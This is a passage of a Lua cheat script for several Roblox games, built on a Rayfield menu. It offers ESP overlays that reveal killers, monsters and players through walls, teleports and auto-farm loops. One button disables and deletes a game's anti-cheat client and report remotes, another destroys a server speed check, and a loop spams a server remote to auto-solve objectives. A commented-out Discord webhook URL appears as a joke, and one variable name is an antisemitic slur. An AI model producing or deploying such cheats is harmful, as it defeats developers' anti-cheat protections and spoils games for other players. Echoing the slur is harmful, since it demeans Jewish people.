    local esp = v:FindFirstChild("esp")
    if esp then
        esp:Destroy()
    end
end

Tab:CreateToggle({
    Name = "locust ESP",
    CurrentValue = false,
    Flag = "locustyESP",

    Callback = function(Value)
        if Value then
            createEsp(guilt)
        else
            removeEsp(guilt)
        end
    end
})
end

--you vs hulk
if game.PlaceId == 101527854251487 then
            _G.NotGames2 = false
     local Tab = Window:CreateTab("main", 93364949241311)
    local function getHulk()
        for _, v in ipairs(Players:GetPlayers()) do
            if v.Team and v.Team.Name == "Hulk" then
                return v.Character
            end
        end
    end

    local function removeHulkEsp()
        for _, v in ipairs(Players:GetPlayers()) do
            if v.Character then
                local esp = v.Character:FindFirstChild("esp")
                if esp then
                    esp:Destroy()
                end
            end
        end
    end

    Tab:CreateToggle({
        Name = "hulk ESP",
        CurrentValue = false,
        Flag = "hulkESP",

        Callback = function(Value)
            if Value then
                local hulk = getHulk()

                if hulk and not hulk:FindFirstChild("esp") then
                    local esp = Instance.new("Highlight")
                    esp.Name = "esp"
                    esp.FillColor = Color3.fromRGB(255, 0, 0)
                    esp.OutlineColor = Color3.fromRGB(255, 255, 255)
                    esp.Parent = hulk
                end
            else
                removeHulkEsp()
            end
        end
    })
end

-- survive an anomaly
if game.PlaceId == 112154382241395 then
                _G.NotGames2 = false
     local Tab = Window:CreateTab("main", 93364949241311)

    Tab:CreateButton({
    Name = "Teleport to Platform",
    Callback = function()
        local player = Players.LocalPlayer
        local character = player.Character or player.CharacterAdded:Wait()
        local hrp = character:WaitForChild("HumanoidRootPart")

        local part = Instance.new("Part")
        part.Name = "TeleportPlatform"
        part.Size = Vector3.new(9000, 1, 9000)
        part.CFrame = CFrame.new(0, 100, 0)
        part.Anchored = true
        part.Transparency = 1
        part.CanCollide = false
        part.CanTouch = false
        part.CanQuery = false
        part.Parent = workspace

        hrp.CFrame = part.CFrame
    end
})
end

--roblox event idk
if game.PlaceId == 74205509034203 then
    local character = Players.LocalPlayer.Character or Players.LocalPlayer.CharacterAdded:Wait()
    local hrp = character:WaitForChild("HumanoidRootPart")
    local tweenService = game:GetService("TweenService")

    _G.NotGames2 = false

    local Mtab = Window:CreateTab("idk", 93364949241311)

    Mtab:CreateButton({
        Name = "Do 2006",
        Callback = function()
            local TWEEN_SPEED = 50 

            local parts = {"1", "2", "3", "4", "5", "6", "7", "8", "9", "10"}

            for _, partName in pairs(parts) do
                local targetPart = workspace:FindFirstChild(partName)
                
                if targetPart and targetPart:IsA("BasePart") then
                    local distance = (targetPart.Position - hrp.Position).Magnitude
                    local tweenTime = distance / TWEEN_SPEED
                    
                    local tweenInfo = TweenInfo.new(
                        tweenTime,
                        Enum.EasingStyle.Linear,
                        Enum.EasingDirection.Out
                    )
                    
                    local tween = tweenService:Create(hrp, tweenInfo, {CFrame = targetPart.CFrame})
                    tween:Play()
                    tween.Completed:Wait()
                end
            end
        end,
    })
end

--bro bite by night copied game 
--bite by daylight
if game.PlaceId == 77631663237227 then
    _G.NotGames2 = false

    local Mtab = Window:CreateTab("idk", 93364949241311)
    Mtab:CreateButton({
        Name = "killer esp",
        Callback = function()
            local killerFolder = workspace:WaitForChild("PLAYERS"):WaitForChild("KILLER")

            local function addESP(v)
                if v:IsA("Model") and not v:FindFirstChild("esp") then
                    local esp = Instance.new("Highlight")
                    esp.Name = "esp"
                    esp.FillColor = Color3.fromRGB(255, 0, 0)
                    esp.OutlineColor = Color3.fromRGB(255, 255, 255)
                    esp.Parent = v
                end
            end

            -- Apply to existing children
            for _, v in ipairs(killerFolder:GetChildren()) do
                addESP(v)
            end

            -- Apply to future children
            killerFolder.ChildAdded:Connect(addESP)
        end,
    })


        Mtab:CreateButton({
        Name = "player esp",
        Callback = function()
            local aliveFolder = workspace:WaitForChild("PLAYERS"):WaitForChild("ALIVE")

            local function addESP(v)
                if v:IsA("Model") and not v:FindFirstChild("esp") then
                    local esp = Instance.new("Highlight")
                    esp.Name = "esp"
                    esp.FillColor = Color3.fromRGB(0, 255, 0)   -- green so it's distinct from killer
                    esp.OutlineColor = Color3.fromRGB(255, 255, 255)
                    esp.FillTransparency = 0.5
                    esp.OutlineTransparency = 0
                    esp.Parent = v
                end
            end

            -- Apply to characters already alive
            for _, v in ipairs(aliveFolder:GetChildren()) do
                addESP(v)
            end

            -- Apply to characters that become alive later
            aliveFolder.ChildAdded:Connect(addESP)
        end,
    })

    Mtab:CreateButton({
        Name = "get rid of anti cheat bruv",
        Callback = function()
            task.spawn(function()
                local LP = game:GetService("Players").LocalPlayer
                local security = LP:FindFirstChild("PlayerScripts")
                security = security and security:FindFirstChild("Security")
                local ac = security and security:FindFirstChild("AntiCheatClient")

                if ac then
                    ac.Enabled = false
                    pcall(function()
                        ac:Destroy()
                    end)
                end

                pcall(function()
                    game:GetService("ReplicatedStorage").AntiCheatReport:Destroy()
                end)

                pcall(function()
                    game:GetService("ReplicatedStorage").CmdrClient.Commands.anticheatlist:Destroy()
                end)
            end)
        end,
    })
        local Interval = 0.5

    
    Mtab:CreateButton({
        Name = "auto gen solve (can get kicked)",
        Callback = function()
           local Players = game:GetService("Players")
            local LP = Players.LocalPlayer

            -- Wait for the remote to exist
            local Event = LP:WaitForChild("PlayerGui")
                :WaitForChild("Gen")
                :WaitForChild("GeneratorMain")
                :WaitForChild("Event")

            -- Auto-check loop
            task.spawn(function()
                while task.wait(Interval) do  -- adjust interval
                    Event:FireServer({
                        Wires = true,
                        Switches = true,
                        Lever = true
                    })
                end
            end)

        end,
    })



    Mtab:CreateSlider({
        Name = "Interval",
        Range = {0.1, 5},
        Increment = 0.1,
        Suffix = "s",
        CurrentValue = 0.5,
        Flag = "GenInterval",

        Callback = function(Value)
            Interval = Value
        end,
    })

end

--horrer natural disater
if game.PlaceId == 119608356053816 then
    _G.NotGames2 = false

    local Mtab = Window:CreateTab("main", 93364949241311)

    local ESPEnabled = false
    local Highlights = {}
    local Connections = {}

    local function isActive(v)
        return string.find(string.lower(v.Name), "active") ~= nil
    end

    local function addESP(v)
        if not isActive(v) or Highlights[v] then
            return
        end

        local highlight = Instance.new("Highlight")
        highlight.Name = "ActiveESP"
        highlight.Adornee = v
        highlight.FillColor = Color3.fromRGB(255, 0, 0)
        highlight.OutlineColor = Color3.fromRGB(255, 255, 255)
        highlight.FillTransparency = 0.5
        highlight.OutlineTransparency = 0
        highlight.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop
        highlight.Parent = game:GetService("CoreGui")

        Highlights[v] = highlight
    end

    local function clearESP()
        for v, highlight in pairs(Highlights) do
            highlight:Destroy()
        end

        table.clear(Highlights)
    end

    Mtab:CreateToggle({
        Name = "Active ESP",
        CurrentValue = false,
        Flag = "ActiveESP",

        Callback = function(Value)
            ESPEnabled = Value

            if Value then
                for _, v in ipairs(workspace:GetDescendants()) do
                    addESP(v)
                end

                Connections.Added = workspace.DescendantAdded:Connect(function(v)
                    if ESPEnabled then
                        addESP(v)
                    end
                end)
            else
                if Connections.Added then
                    Connections.Added:Disconnect()
                    Connections.Added = nil
                end

                clearESP()
            end
        end
    })
end


--another bite by night clone
if game.PlaceId == 127294452051931 then
    _G.NotGames2 = false

    local Mtab = Window:CreateTab("main", 93364949241311)

    Mtab:CreateToggle({
        Name = "enable jump",
        CurrentValue = false,
        Flag = "ActiveESP",
        Callback = function(Value)
            local character = game.Players.LocalPlayer.Character
            local humanoid = character and character:FindFirstChildOfClass("Humanoid")

            if humanoid then
                humanoid.JumpPower = Value and 100 or 50
            end
        end
    })


    Mtab:CreateButton({
        Name = "killer esp",
        Callback = function()
            local killerFolder = workspace:WaitForChild("PLAYERS"):WaitForChild("KILLER")

            local function addESP(v)
                if v:IsA("Model") and not v:FindFirstChild("esp") then
                    local esp = Instance.new("Highlight")
                    esp.Name = "esp"
                    esp.FillColor = Color3.fromRGB(255, 0, 0)
                    esp.OutlineColor = Color3.fromRGB(255, 255, 255)
                    esp.Parent = v
                end
            end

            -- Apply to existing children
            for _, v in ipairs(killerFolder:GetChildren()) do
                addESP(v)
            end

            -- Apply to future children
            killerFolder.ChildAdded:Connect(addESP)
        end,
    })


    Mtab:CreateButton({
        Name = "player esp",
        Callback = function()
            local aliveFolder = workspace:WaitForChild("PLAYERS"):WaitForChild("ALIVE")

            local function addESP(v)
                if v:IsA("Model") and not v:FindFirstChild("esp") then
                    local esp = Instance.new("Highlight")
                    esp.Name = "esp"
                    esp.FillColor = Color3.fromRGB(0, 255, 0)   -- green so it's distinct from killer
                    esp.OutlineColor = Color3.fromRGB(255, 255, 255)
                    esp.FillTransparency = 0.5
                    esp.OutlineTransparency = 0
                    esp.Parent = v
                end
            end

            -- Apply to characters already alive
            for _, v in ipairs(aliveFolder:GetChildren()) do
                addESP(v)
            end

            -- Apply to characters that become alive later
            aliveFolder.ChildAdded:Connect(addESP)
        end,
    })
end

--the cone
if game.PlaceId == 77119678103764 then
    _G.NotGames2 = false

    local Mtab = Window:CreateTab("main", 93364949241311)

    local cone = workspace:WaitForChild("Cone")
    local keysFolder = workspace:WaitForChild("SegmentMaze"):WaitForChild("Keys")

    local ConeESP = false
    local KeyESP = false

    local ESPObjects = {}

    local function createEsp(v)
        if not v or ESPObjects[v] then
            return
        end

        local esp = Instance.new("Highlight")
        esp.Name = "esp"
        esp.FillColor = Color3.fromRGB(255, 0, 0)
        esp.OutlineColor = Color3.fromRGB(255, 255, 255)
        esp.Adornee = v
        esp.Parent = v

        ESPObjects[v] = esp
    end

    local function removeEsp(v)
        if ESPObjects[v] then
            ESPObjects[v]:Destroy()
            ESPObjects[v] = nil
        end
    end

    local function updateCone()
        if ConeESP then
            createEsp(cone)
        else
            removeEsp(cone)
        end
    end

    local function updateKeys()
        if KeyESP then
            for _, v in ipairs(keysFolder:GetChildren()) do
                createEsp(v)
            end
        else
            for _, v in ipairs(keysFolder:GetChildren()) do
                removeEsp(v)
            end
        end
    end

    Mtab:CreateToggle({
        Name = "Cone ESP",
        CurrentValue = false,
        Flag = "ConeESP",
        Callback = function(Value)
            ConeESP = Value
            updateCone()
        end
    })

    Mtab:CreateToggle({
        Name = "Key ESP",
        CurrentValue = false,
        Flag = "KeyESP",
        Callback = function(Value)
            KeyESP = Value
            updateKeys()
        end
    })

    keysFolder.ChildAdded:Connect(function(v)
        if KeyESP then
            createEsp(v)
        end
    end)
end

--intruder thing ig unfamillar
if game.PlaceId == 120386631415349 then
        _G.NotGames2 = false

    local Mtab = Window:CreateTab("main", 93364949241311)

    local intruder = workspace.IntruderSystem.Intruder

    Mtab:CreateToggle({
        Name = "intruder ESP",
        CurrentValue = false,
        Flag = "IntruderESP",
        Callback = function(Value)
            if Value then
                local esp = Instance.new("Highlight")
                esp.Name = "esp"
                esp.FillColor = Color3.fromRGB(255, 0, 0)
                esp.OutlineColor = Color3.fromRGB(255, 255, 255)
                esp.Adornee = intruder
                esp.Parent = intruder
            else
                local esp = intruder:FindFirstChild("esp")
                if esp then
                    esp:Destroy()
                end
            end
        end
    })

    local ESPEnabled = false
local ESPObjects = {}

local function updateESP()
    local folder = workspace:WaitForChild("GenesStorage")

    for _, v in ipairs(folder:GetChildren()) do
        local completed = v:GetAttribute("Completed")

        if ESPEnabled and not completed then
            if not v:FindFirstChild("esp") then
                local esp = Instance.new("Highlight")
                esp.Name = "esp"
                esp.FillColor = Color3.fromRGB(255, 0, 0)
                esp.OutlineColor = Color3.fromRGB(255, 255, 255)
                esp.Parent = v

                ESPObjects[v] = esp
            end
        else
            if ESPObjects[v] then
                ESPObjects[v]:Destroy()
                ESPObjects[v] = nil
            end
        end
    end
end

Mtab:CreateToggle({
    Name = "Genes ESP",
    CurrentValue = false,
    Flag = "GenesESP",

    Callback = function(Value)
        ESPEnabled = Value
        updateESP()
    end
})

workspace.GenesStorage.ChildAdded:Connect(function()
    if ESPEnabled then
        updateESP()
    end
end)

-- Update when the Completed attribute changes
for _, v in ipairs(workspace.GenesStorage:GetChildren()) do
    v:GetAttributeChangedSignal("IsRepaired"):Connect(function()
        if ESPEnabled then
            updateESP()
        end
    end)
end


Mtab:CreateToggle({
    Name = "Exit Computer ESP",
    CurrentValue = false,
    Flag = "ExitComputerESP",

    Callback = function(Value)
        local exitComputer = workspace:WaitForChild("ExitComputer")
        local esp = exitComputer:FindFirstChild("esp")

        if Value then
            if not esp then
                esp = Instance.new("Highlight")
                esp.Name = "esp"
                esp.FillColor = Color3.fromRGB(255, 0, 0)
                esp.OutlineColor = Color3.fromRGB(255, 255, 255)
                esp.Adornee = exitComputer
                esp.Parent = exitComputer
            end
        else
            if esp then
                esp:Destroy()
            end
        end
    end
})

Mtab:CreateToggle({
    Name = "Exit Door ESP",
    CurrentValue = false,
    Flag = "ExitDoorESP",

    Callback = function(Value)
        local exitDoor = workspace:WaitForChild("ExitDoor")
        local esp = exitDoor:FindFirstChild("esp")

        if Value then
            if not esp then
                esp = Instance.new("Highlight")
                esp.Name = "esp"
                esp.FillColor = Color3.fromRGB(255, 0, 0)
                esp.OutlineColor = Color3.fromRGB(255, 255, 255)
                esp.Adornee = exitDoor
                esp.Parent = exitDoor
            end
        else
            if esp then
                esp:Destroy()
            end
        end
    end
})

end

--idk i forgot what this game is called but its a horror game
if game.PlaceId == 123104944483519 then
        _G.NotGames2 = false
    local Mtab = Window:CreateTab("main", 93364949241311)

    local monster = workspace:WaitForChild("Monster")

    local PickupESP = false
    local MonsterESP = false

    local ESPObjects = {}

    local function createESP(v, color)
        if not v or ESPObjects[v] then
            return
        end

        local esp = Instance.new("Highlight")
        esp.Name = "esp"
        esp.FillColor = color
        esp.OutlineColor = Color3.fromRGB(255, 255, 255)
        esp.FillTransparency = 0.5
        esp.Adornee = v
        esp.Parent = v

        ESPObjects[v] = esp
    end

    local function removeESP(v)
        if ESPObjects[v] then
            ESPObjects[v]:Destroy()
            ESPObjects[v] = nil
        end
    end

    -- Monster ESP
    local function updateMonster()
        if MonsterESP then
            createESP(monster, Color3.fromRGB(255, 0, 0))
        else
            removeESP(monster)
        end
    end

    -- Pickup ESP
    local function updatePickups()
        for _, v in ipairs(workspace:GetDescendants()) do
            if v:IsA("Model") and v ~= monster then
                if PickupESP then
                    createESP(v, Color3.fromRGB(0, 255, 0))
                else
                    removeESP(v)
                end
            end
        end
    end

    Mtab:CreateToggle({
        Name = "Monster ESP",
        CurrentValue = false,
        Flag = "MonsterESP",
        Callback = function(Value)
            MonsterESP = Value
            updateMonster()
        end
    })

    Mtab:CreateToggle({
        Name = "Pickup ESP",
        CurrentValue = false,
        Flag = "PickupESP",
        Callback = function(Value)
            PickupESP = Value
            updatePickups()
        end
    })

    workspace.DescendantAdded:Connect(function(v)
        if PickupESP and v:IsA("Model") and v ~= monster then
            createESP(v, Color3.fromRGB(0, 255, 0))
        end
    end)

    --discord.com/api/webhooks/1131878821554797632/0g1r7k6J8X5Z9n3x4y5z6a7b8c9d0e1f2g3h4i5j6k7l8m9n0o1p2q3r4s5t6u7v8w9x0y1z2
--haha you thought this was a logger 

    local Players = game:GetService("Players")
local LocalPlayer = Players.LocalPlayer

local PlayerESP = false
local PlayerHighlights = {}

local function createPlayerESP(player)
    if player == LocalPlayer then
        return
    end

    local character = player.Character
    if not character then
        return
    end

    if PlayerHighlights[player] then
        PlayerHighlights[player]:Destroy()
    end

    local esp = Instance.new("Highlight")
    esp.Name = "PlayerESP"
    esp.FillColor = Color3.fromRGB(0, 170, 255)
    esp.OutlineColor = Color3.fromRGB(255, 255, 255)
    esp.FillTransparency = 0.5
    esp.Adornee = character
    esp.Parent = character

    PlayerHighlights[player] = esp
end

local function removePlayerESP(player)
    if PlayerHighlights[player] then
        PlayerHighlights[player]:Destroy()
        PlayerHighlights[player] = nil
    end
end

Mtab:CreateToggle({
    Name = "Player ESP",
    CurrentValue = false,
    Flag = "PlayerESP",

    Callback = function(Value)
        PlayerESP = Value

        for _, player in ipairs(Players:GetPlayers()) do
            if Value then
                createPlayerESP(player)
            else
                removePlayerESP(player)
            end
        end
    end
})

Players.PlayerAdded:Connect(function(player)
    player.CharacterAdded:Connect(function()
        if PlayerESP then
            task.wait(0.5)
            createPlayerESP(player)
        end
    end)
end)

for _, player in ipairs(Players:GetPlayers()) do
    player.CharacterAdded:Connect(function()
        if PlayerESP then
            task.wait(0.5)
            createPlayerESP(player)
        end
    end)
end

Players.PlayerRemoving:Connect(removePlayerESP)

Mtab:CreateButton({
    Name = "Teleport to Lift",
    Callback = function()
        local player = game:GetService("Players").LocalPlayer
        local character = player.Character or player.CharacterAdded:Wait()
        local hrp = character:WaitForChild("HumanoidRootPart")

        local floor = workspace:WaitForChild("Map")
            :WaitForChild("Lift")
            :WaitForChild("Floor")

        if floor:IsA("BasePart") then
            hrp.CFrame = floor.CFrame + Vector3.new(0, 3, 0)
        elseif floor:IsA("Model") then
            hrp.CFrame = floor:GetPivot() + Vector3.new(0, 3, 0)
        end
    end
})
end

--i forget
if game.PlaceId == 1 then
    
    _G.NotGames2 = false

    local Mtab = Window:CreateTab("main", 93364949241311)

    local speedcheck = game:GetService("ReplicatedStorage").RemoteEvents.Main.GetSpeed

    local function createESP(v)
        if not v or v:FindFirstChild("esp") then
            return
        end

        local esp = Instance.new("Highlight")
        esp.Name = "esp"
        esp.FillColor = Color3.fromRGB(255, 0, 0)
        esp.OutlineColor = Color3.fromRGB(255, 255, 255)
        esp.FillTransparency = 0.5
        esp.Adornee = v
        esp.Parent = v

        return esp
    end

    local function removeESP(v)
        if not v then return end

        local esp = v:FindFirstChild("esp")
        if esp then
            esp:Destroy()
        end
    end

    Mtab:CreateToggle({
        Name = "killer ESP",
        CurrentValue = false,
        Flag = "MonsterESP",

        Callback = function(Value)
            if Value then
                createESP(workspace.Monster)
            else
                removeESP(workspace.Monster)
            end
        end
    })

    Mtab:CreateToggle({
        Name = "sPeed check bypass maybe",
        CurrentValue = false,
        Flag = "SpeedCheckBypass",

        Callback = function(Value)
            if Value then
                speedcheck:Destroy()
            else
                
            end
        end
    })

end

--arsenal
if game.PlaceId == 286090429 then

    _G.NotGames2 = false

    local Mtab = Window:CreateTab("main", 93364949241311)


    Mtab:CreateToggle({
        Name = "no recoil",
        CurrentValue = false,
        Flag = "MonsterESP",

        Callback = function(Value)
            if Value then
                local weapon = game:GetService("ReplicatedStorage").Weapons
                local melea = game:GetService("ReplicatedStorage").Melees

                for i,v in pairs(workspace:GetDescendants()) do
                    if v:IsA("NumberValue") and v.Name == "RecoilControl" then
                        v.Value = 0
                    end
                end
            end
        end
    })

end

--my cookie factory
if game.PlaceId == 118004288206075 then
    local Tab = Window:CreateTab("Main", 4483362458)

        _G.NotGames2 = false
    --its only gonna work for area 1 fix it yourself

    local Players = game:GetService("Players")
    local ReplicatedStorage = game:GetService("ReplicatedStorage")
    local player = Players.LocalPlayer

    -- Character / HRP handling
    local character = player.Character or player.CharacterAdded:Wait()
    local hrp = character:WaitForChild("HumanoidRootPart")

    player.CharacterAdded:Connect(function(char)
        character = char
        hrp = char:WaitForChild("HumanoidRootPart")
    end)

    -- Wait for base
    local bases = workspace:WaitForChild("Bases")
    local base
    while not base do
        for _, v in bases:GetDescendants() do
            if v.Name == "Factory" and v.Parent.Name == player.Name then
                base = v
                break
            end
        end
        if not base then
            task.wait(0.5)
        end
    end

    local areas = base:WaitForChild("Areas")
    local area1 = areas:WaitForChild("1")
    local buttons = area1:WaitForChild("PurchaseButtons")
    local placed = ReplicatedStorage:WaitForChild("Remotes"):WaitForChild("Placed")

    local function notify(title, enabled)
        Rayfield:Notify({
            Title = title,
            Content = enabled and "Enabled" or "Disabled",
            Duration = 3
        })
    end

    -- Runs step() repeatedly while the toggle is on
    local function createLoopToggle(name, flag, interval, step)
        local enabled = false
        local currentRun = 0

        Tab:CreateToggle({
            Name = name,
            CurrentValue = false,
            Flag = flag,
            Callback = function(value)
                enabled = value
                currentRun += 1
                local run = currentRun

                if value then
                    task.spawn(function()
                        local function isActive()
                            return enabled and run == currentRun
                        end

                        while isActive() do
                            step(isActive)
                            task.wait(interval)
                        end
                    end)
                end

                notify(name, value)
            end,
        })
    end

    -------------------------------------------------
    -- Auto Buy Buttons
    -------------------------------------------------
    local function touchButton(part)
        local root = hrp
        if not (root and root.Parent and part.Parent) then return end

        firetouchinterest(root, part, 0)
        task.wait()
        firetouchinterest(root, part, 1)
    end

    createLoopToggle("Auto Buy Buttons", "AutoBuyButtons", 0.5, function(isActive)
        for _, obj in buttons:GetDescendants() do
            if not isActive() then break end

            local part = obj.Parent
            if obj:IsA("TouchTransmitter") and part and part:IsA("BasePart") then
                touchButton(part)
            end
        end
    end)

    -------------------------------------------------
    -- Conveyor Prompts
    -------------------------------------------------
    local function firePrompt(objectName)
        local conveyor = area1:FindFirstChild("Conveyor")
        local object = conveyor and conveyor:FindFirstChild(objectName)
        local prompt = object and object:FindFirstChildWhichIsA("ProximityPrompt", true)
        if not (prompt and prompt.Enabled) then return end

        prompt.HoldDuration = 0
        prompt.MaxActivationDistance = 100
        prompt.RequiresLineOfSight = false
        fireproximityprompt(prompt)
    end

    createLoopToggle("Auto Take Dough", "AutoTakeDough", 0.1, function()
        firePrompt("TakeDough")
    end)

    createLoopToggle("Auto Take Finished", "AutoTakeFinished", 0.1, function()
        firePrompt("Finished")
    end)

    -------------------------------------------------
    -- Auto Place
    -------------------------------------------------
    local function getTopPosition(part)
        local cf, size = part.CFrame, part.Size
        local halfHeight = (
            math.abs(cf.RightVector.Y) * size.X
            + math.abs(cf.UpVector.Y) * size.Y
            + math.abs(cf.LookVector.Y) * size.Z
        ) / 2

        return part.Position + Vector3.new(0, halfHeight, 0)
    end

    createLoopToggle("Auto Place", "AutoPlace", 0.5, function(isActive)
        local char = player.Character
        local humanoid = char and char:FindFirstChildOfClass("Humanoid")
        local backpack = player:FindFirstChildOfClass("Backpack")
        if not (humanoid and humanoid.Health > 0 and backpack) then return end

        local tableFolder = base:FindFirstChild("Table")
        local model = tableFolder and tableFolder:FindFirstChild("TableModel")
        local top = model and model:FindFirstChild("Top")
        if not (top and top:IsA("BasePart")) then return end

        local tool = char:FindFirstChildOfClass("Tool")
        if not tool then
            tool = backpack:FindFirstChildOfClass("Tool")
            if not tool then return end

            humanoid:EquipTool(tool)
            task.wait(0.2) -- let the server register the equip
        end

        if not isActive() or tool.Parent ~= char then return end

        placed:FireServer(top, getTopPosition(top), { false })
    end)
end

--dont trust your friends
if game.PlaceId == 73150908557710 then
        _G.NotGames2 = false
    local Tab = Window:CreateTab("Visuals", 4483362458)
    local player = game:GetService("Players").LocalPlayer

    local enabled = false
    local currentRun = 0
    local cache = {} -- [target] = { highlight, billboard, label }

    local function getTargets()
        local targets = {}
        for _, obj in workspace:GetChildren() do
            if obj.Name ~= "Monster" then continue end

            for _, target in (obj:IsA("Folder") and obj:GetChildren() or { obj }) do
                if target:IsA("Model") or target:IsA("BasePart") then
                    targets[target] = true
                end
            end
        end
        return targets
    end

    local function remove(target)
        local esp = cache[target]
        if not esp then return end

        esp.highlight:Destroy()
        esp.billboard:Destroy()
        cache[target] = nil
    end

    local function create(target)
        local highlight = Instance.new("Highlight")
        highlight.FillColor = Color3.fromRGB(255, 0, 0)
        highlight.FillTransparency = 0.6
        highlight.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop
        highlight.Adornee = target
        highlight.Parent = target

        local billboard = Instance.new("BillboardGui")
        billboard.Size = UDim2.fromOffset(200, 30)
        billboard.StudsOffsetWorldSpace = Vector3.new(0, 4, 0)
        billboard.AlwaysOnTop = true
        billboard.Parent = target

        local label = Instance.new("TextLabel")
        label.Size = UDim2.fromScale(1, 1)
        label.BackgroundTransparency = 1
        label.TextColor3 = Color3.fromRGB(255, 80, 80)
        label.TextStrokeTransparency = 0
        label.TextSize = 14
        label.Font = Enum.Font.GothamBold
        label.Parent = billboard

        cache[target] = { highlight = highlight, billboard = billboard, label = label }
    end

    local function update()
        local targets = getTargets()

        for target in cache do
            if not targets[target] then remove(target) end
        end

        local root = player.Character and player.Character:FindFirstChild("HumanoidRootPart")

        for target in targets do
            local esp = cache[target]
            if esp and not (esp.highlight.Parent and esp.billboard.Parent) then
                remove(target)
                esp = nil
            end
            if not esp then
                create(target)
                esp = cache[target]
            end

            local part = target:IsA("BasePart") and target
                or target.PrimaryPart
                or target:FindFirstChildWhichIsA("BasePart", true)
            esp.billboard.Adornee = part

            local distance = root and part and math.floor((part.Position - root.Position).Magnitude)
            esp.label.Text = distance and `{target.Name} [{distance}]` or target.Name
        end
    end

    Tab:CreateToggle({
        Name = "Monster ESP",
        CurrentValue = false,
        Flag = "MonsterESP",
        Callback = function(value)
            enabled = value
            currentRun += 1
            local run = currentRun

            if value then
                task.spawn(function()
                    while enabled and run == currentRun do
                        update()
                        task.wait(0.1)
                    end
                end)
            else
                for target in cache do
                    remove(target)
                end
            end
        end,
    })
end

--goofan
if game.PlaceId == 124370608654419 then
            _G.NotGames2 = false
	local Tab = Window:CreateTab("Visuals", 4483362458)
	local player = game:GetService("Players").LocalPlayer
	local goofy = workspace:WaitForChild("Monster"):WaitForChild("Gofan")

	-- Create the Highlight instance inside the target model/part
	local highlight = Instance.new("Highlight")
	highlight.Name = "GofanHighlight"
	highlight.FillColor = Color3.fromRGB(255, 0, 0) -- Red fill
	highlight.OutlineColor = Color3.fromRGB(255, 255, 255) -- White outline
	highlight.FillTransparency = 0.5
	highlight.OutlineTransparency = 0
	highlight.Enabled = false -- Starts turned off
	highlight.Parent = goofy

	-- Create the Toggle in your Visuals tab
	local Toggle = Tab:CreateToggle({
		Name = "Highlight Gofan",
		CurrentValue = false,
		Flag = "GofanHighlightToggle",
		Callback = function(Value)
			highlight.Enabled = Value
		end,
	})
end

--pooh
if game.PlaceId == 127973213408735 then
            _G.NotGames2 = false
    local Tab = Window:CreateTab("Visuals", 4483362458)

    local poo = workspace:WaitForChild("PoohMonster")
    local search = workspace:WaitForChild("Search Items")
    local honey = workspace:WaitForChild("HoneyBottles")

    local catwalkgoneyay = workspace:FindFirstChild("Invisible barrier cat walk")

    if catwalkgoneyay then
        catwalkgoneyay:Destroy()
    end

    -- Pooh Highlight
    local highlight = Instance.new("Highlight")
    highlight.Name = "PoohHighlight"
    highlight.FillColor = Color3.fromRGB(255, 0, 0)
    highlight.OutlineColor = Color3.fromRGB(255, 255, 255)
    highlight.FillTransparency = 0.5
    highlight.Enabled = false
    highlight.Adornee = poo
    highlight.Parent = poo

    Tab:CreateToggle({
        Name = "Highlight Pooh",
        CurrentValue = false,
        Flag = "PoohHighlightToggle",
        Callback = function(Value)
            highlight.Enabled = Value
        end,
    })

    -- Generic Folder ESP
    local function createFolderESP(folder, espName, color)
        local enabled = false
        local highlights = {}

        local function addESP(object)
            if not (object:IsA("Model") or object:IsA("BasePart")) then
                return
            end

            if highlights[object] then
                return
            end

            local esp = Instance.new("Highlight")
            esp.Name = espName
            esp.FillColor = color
            esp.OutlineColor = Color3.fromRGB(255, 255, 255)
            esp.FillTransparency = 0.5
            esp.Adornee = object
            esp.Enabled = enabled
            esp.Parent = object

            highlights[object] = esp
        end

        local function removeESP(object)
            if highlights[object] then
                highlights[object]:Destroy()
                highlights[object] = nil
            end
        end

        local function updateESP()
            for _, object in ipairs(folder:GetDescendants()) do
                if object:IsA("Model") or object:IsA("BasePart") then
                    addESP(object)
                end
            end

            for object, esp in pairs(highlights) do
                if not object:IsDescendantOf(folder) then
                    removeESP(object)
                end
            end
        end

        folder.DescendantAdded:Connect(function(object)
            if enabled then
                addESP(object)
            end
        end)

        folder.DescendantRemoving:Connect(function(object)
            removeESP(object)
        end)

        return function(state)
            enabled = state

            if enabled then
                updateESP()
            end

            for _, esp in pairs(highlights) do
                esp.Enabled = enabled
            end
        end
    end

    -- Search Items ESP
    local toggleSearchESP = createFolderESP(
        search,
        "SearchItemESP",
        Color3.fromRGB(0, 255, 0)
    )

    Tab:CreateToggle({
        Name = "Search Items ESP",
        CurrentValue = false,
        Flag = "SearchItemsESP",
        Callback = toggleSearchESP,
    })

    -- Honey Bottles ESP
    local toggleHoneyESP = createFolderESP(
        honey,
        "HoneyBottleESP",
        Color3.fromRGB(255, 200, 0)
    )

    Tab:CreateToggle({
        Name = "Honey Bottles ESP",
        CurrentValue = false,
        Flag = "HoneyBottlesESP",
        Callback = toggleHoneyESP,
    })

    -- Remove Walls
    local function removeWalls()
        for _, v in ipairs(workspace:GetDescendants()) do
            if v.Name:lower():find("wall", 1, true) then
                v:Destroy()
            end
        end
    end

    Tab:CreateToggle({
        Name = "Remove Walls",
        CurrentValue = false,
        Flag = "RemoveWalls",
        Callback = function(Value)
            if Value then
                removeWalls()
            end
        end,
    })

    local lockers = workspace:WaitForChild("ChristmasDecor"):WaitForChild("Lockers")

    local lockerHighlight = Instance.new("Highlight")
    lockerHighlight.Name = "LockerESP"
    lockerHighlight.FillColor = Color3.fromRGB(0, 255, 255)
    lockerHighlight.OutlineColor = Color3.fromRGB(255, 255, 255)
    lockerHighlight.FillTransparency = 0.5
    lockerHighlight.Enabled = false
    lockerHighlight.Adornee = lockers
    lockerHighlight.Parent = lockers

    Tab:CreateToggle({
        Name = "Locker ESP",
        CurrentValue = false,
        Flag = "LockerESP",
        Callback = function(Value)
            lockerHighlight.Enabled = Value
        end,
    })
end

--ts was  a waste of time
if game.PlaceId == 117097415191933 then
            _G.NotGames2 = false
    local Tab = Window:CreateTab("Visuals", 4483362458)
    local jews = workspace:WaitForChild("FlightNpcs")

    local lounge = workspace.FlightMap.Scenes.Gate.Lounge.Barrier

    local function removeNPCs()
        for _, v in ipairs(jews:GetDescendants()) do
            if v:IsA("Model") then
                v:Destroy()
            end
        end
    end

    Tab:CreateToggle({
        Name = "Remove Flight NPCs",
        CurrentValue = false,
        Flag = "becomeanartist",
        Callback = function(Value)
            if Value then
                removeNPCs()
            end
        end,
    })

    
